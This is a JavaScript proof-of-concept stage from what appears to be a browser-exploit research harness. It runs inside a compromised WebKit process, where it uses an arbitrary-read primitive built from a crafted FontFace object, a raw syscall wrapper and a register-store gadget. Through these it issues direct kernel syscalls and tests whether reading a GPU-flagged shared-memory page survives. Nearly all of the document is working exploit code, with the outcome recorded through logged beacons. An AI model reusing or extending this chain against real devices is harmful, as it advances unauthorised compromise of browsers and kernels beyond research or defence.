// p917 -- does a READ of the GPU-bit shm page survive where the write does not? (bench hex0x42424242, 2026-12-16)
//
// WHY: sections 2n and 2o measured that the first CPU WRITE to a shm page mapped with
// PROT_READ|PROT_GPU_READ ends the process, 31/31 (MAP_PRIVATE) and 22/22 (MAP_SHARED). Both
// probes wrote. This is variant (b): the same MAP_PRIVATE page, and a READ instead.
// A read fault on a PROT_GPU_READ page takes a different path through the pager than a write
// fault does, and nothing in the repository says the read dies.
//
// HOW THE READ IS MADE. read_memory(address, 8) is the harness's own reader (boot.bench-ext.js
// :36): it packs a FontFace graph that points at the address and has WebKit serialise it as a
// CSS string. That is a CPU read by WebKit code inside this same WebContent process -- no
// pivot, no ROP. So unlike the store probes there is no PC_PRE / SETTER_RETURN pair to prove
// the touch was made: the SH_CALL that announces the read is flushed BEFORE it, and SH_R6 /
// SH_SUM exist only if the process survives the read. A capture that ends at the SH_CALL is
// the measurement.
//
//   r0  mmap a scratch page (477, anon)
//   r1  paint "/dev/gc"
//   r2  readback; open("/dev/gc", O_RDWR)                      -> gcfd  (kept so the capture records it)
//   r3  shm_open(SHM_ANON, O_RDWR)                             -> shmfd
//   r4  ftruncate(shmfd, 0x4000)
//   r5  mmap(0, 0x4000, 0x11, MAP_PRIVATE, shmfd, 0)           -> P     (accepted 2/2 in 2m, 31/31 in 2n)
//   r6  mlock(P, 0x4000)
//   r7  announce and MAKE THE READ. Nothing is written. The read is the LAST thing this round
//       does; no verdict is emitted after it in the same round.
//   r8  summary (only reached if the read returned)
//
// READING:
//   SH_R6 read_ok=1, any value   the page is READABLE: a live GPU-mapped page on 14.10
//   process ends at the SH_CALL  the read is lethal too; variant (b) closed, the path is closed
//   ROUND_ERR right after the read   the reader threw a harness error (range, decode, restore) on a
//                                    live process: NOT a page verdict, and no summary is emitted
//   any earlier gate -1           the named refusal; no read is made
// Re-assignable globals.
function gr_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 9;

  if (!globalThis.GR) {
    globalThis.GR = {
      MMAP: 477, OPEN: 5, MLOCK: 203, FTRUNCATE: 480, SHM_OPEN: 482,
      PROT_R: 1, PROT_GPU_R: 0x10, MAP_PRIVATE: 2, MAP_ANON: 0x1000, O_RDWR: 2,
      page: 0, P: 'na', done: false,
      gcfd: 'na', e_gc: 'na', shmfd: 'na', e_shm: 'na', ftr: 'na', e_ftr: 'na',
      e_P: 'na', lock: 'na', e_lock: 'na', read: null, readErr: '',
    };
    const K = globalThis.GR;
    K.PATH = '/dev/gc';
  }
  const K = globalThis.GR;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 'na' : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_GR');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  const readQ = (addr) => {
    const b = read_memory(Number(addr), 8, 'GR_Q');
    let q = 0n;
    for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
    return q;
  };
  const code = (ret, e) => (ret === -1) ? e : (ret === 'na' ? 'na' : '0');
  const hx = v => (v === 'na' || v === undefined || v === null) ? 'na' : '0x' + (v >>> 0).toString(16);
  const paintPath = () => {
    const bytes = [];
    for (let i = 0; i < K.PATH.length; i++) bytes.push(K.PATH.charCodeAt(i));
    bytes.push(0);
    while (bytes.length % 8) bytes.push(0);
    const out = [];
    for (let i = 0; i < bytes.length; i += 8) {
      let q = 0n;
      for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[i + j]);
      out.push(store(q, K.page + i));
    }
    return out;
  };
  const finish = (verdict, extra) => {
    beacon('GR_SUM', 'gcfd=' + K.gcfd + '|errno_open=' + code(K.gcfd, K.e_gc) +
      '|shmfd=' + K.shmfd + '|errno_shm=' + code(K.shmfd, K.e_shm) +
      '|ftruncate=' + K.ftr + '|errno_ftr=' + code(K.ftr, K.e_ftr) +
      '|P=' + hx(K.P) + '|errno_P=' + code(K.P, K.e_P) +
      '|mlock=' + K.lock + '|errno_mlock=' + code(K.lock, K.e_lock) +
      '|read=' + (K.read === null ? 'none' : '0x' + K.read.toString(16)) + '|read_err=' + (K.readErr || 'none') +
      '|verdict=' + verdict + '|done=1' + (extra ? '|' + extra : ''));
    flush_beacons();
    K.done = true;
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0])];
  } else if (r === 1) {
    K.page = s64(P[1]);
    beacon('GR_SETUP', 'page=' + hx(K.page) + '|done=1');
    flush_beacons();
    if (!(Number.isSafeInteger(K.page) && K.page > 0x10000)) { finish('scratch_mmap_refused'); plan = getpid(); }
    else {
      plan = paintPath().concat([getpid()[0]]);
      beacon('GR_CALL', 'op=paint_path|len=' + K.PATH.length);
      flush_beacons();
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
      const b = read_memory(Number(K.page), 8, 'GR_PATH');
      let q = 0n;
      for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
      K.pathOk = (q === 0x0063672f7665642fn);
      beacon('GR_WRITE', 'readback=' + (K.pathOk ? 'ok' : 'mismatch') + '|done=1');
      flush_beacons();
      if (!K.pathOk) { finish('PATH_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('GR_CALL', 'op=open|path=page|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.OPEN, [K.page, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
      K.gcfd = s64(P[1]); K.e_gc = errnoAt(P[2]);
      beacon('GR_R1', 'open_gc=' + K.gcfd + '|errno=' + code(K.gcfd, K.e_gc) + '|done=1');
      flush_beacons();
      if (!(K.gcfd > 2 && K.gcfd < 64)) { finish('GC_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GR_CALL', 'op=shm_open|path=SHM_ANON|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.SHM_OPEN, [1, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 4) {
    if (K.done) { plan = getpid(); }
    else {
      K.shmfd = s64(P[1]); K.e_shm = errnoAt(P[2]);
      beacon('GR_R2', 'shm_open=' + K.shmfd + '|errno=' + code(K.shmfd, K.e_shm) + '|done=1');
      flush_beacons();
      if (!(K.shmfd > 2 && K.shmfd < 64)) { finish('SHM_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GR_CALL', 'op=ftruncate|fd=' + K.shmfd + '|len=0x4000');
        flush_beacons();
        plan = [sc(K.FTRUNCATE, [K.shmfd, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 5) {
    if (K.done) { plan = getpid(); }
    else {
      K.ftr = s64(P[1]); K.e_ftr = errnoAt(P[2]);
      beacon('GR_R3', 'ftruncate=' + K.ftr + '|errno=' + code(K.ftr, K.e_ftr) + '|done=1');
      flush_beacons();
      if (K.ftr === -1) { finish('FTRUNCATE_REFUSED'); plan = getpid(); }
      else {
        beacon('GR_CALL', 'op=mmap_priv|fd=' + K.shmfd + '|prot=0x11|MAP_PRIVATE|len=0x4000|warn=prot_0x10_on_shm');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 6) {
    if (K.done) { plan = getpid(); }
    else {
      K.P = s64(P[1]); K.e_P = errnoAt(P[2]);
      beacon('GR_R4', 'P=' + hx(K.P) + '|errno=' + code(K.P, K.e_P) + '|done=1');
      flush_beacons();
      if (K.P === -1) { finish('SHM_GPU_BIT_REFUSED'); plan = getpid(); }
      else { plan = [sc(K.MLOCK, [K.P, 0x4000]), call(T.errno_fn, [])]; }
    }
  } else if (r === 7) {
    if (K.done) { plan = getpid(); }
    else {
      K.lock = s64(P[1]); K.e_lock = errnoAt(P[2]);
      beacon('GR_R5', 'mlock=' + K.lock + '|errno=' + code(K.lock, K.e_lock) + '|done=1');
      flush_beacons();
      if (K.lock === -1) { finish('MLOCK_REFUSED'); plan = getpid(); }
      else {
        // THE READ. Announced and flushed first: on the write probes this step ended the
        // process 31/31 and 22/22. There is no pivot here, so this beacon is the last record
        // if the read is lethal.
        //
        // NOTHING AFTER THE READ MAY EMIT A VERDICT ON THE PAGE. The read is the last
        // statement of this round that touches the page; its value is only recorded, and the
        // verdict is emitted in the NEXT round. If the process ends inside the read there is
        // no next round and no summary: a capture that stops at the GR_CALL is the datum.
        // (A catch here would swallow a fatal read and fabricate a verdict, so there is none.)
        beacon('GR_CALL', 'op=read|addr=' + hx(K.P + 0x1000) + '|len=8|warn=first_touch_of_gpu_page_BY_READ');
        flush_beacons();
        K.read = readQ(K.P + 0x1000);                 // throws only a reader error on a live process
        plan = getpid();
      }
    }
  } else if (r === 8) {
    if (K.done) { plan = getpid(); }
    else {
      // reached only if the read returned
      beacon('GR_R6', 'read_ok=1|value=0x' + K.read.toString(16) + '|done=1');
      flush_beacons();
      finish('SHM_GPU_PAGE_READABLE');
      plan = getpid();
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1', 'call2'];
  return plan;
}

function gr_done() {
  return (globalThis.POC_ROUND || 0) >= 8 || (globalThis.GR && globalThis.GR.done === true);
}

var poc_run = gr_run;
var poc_done = gr_done;
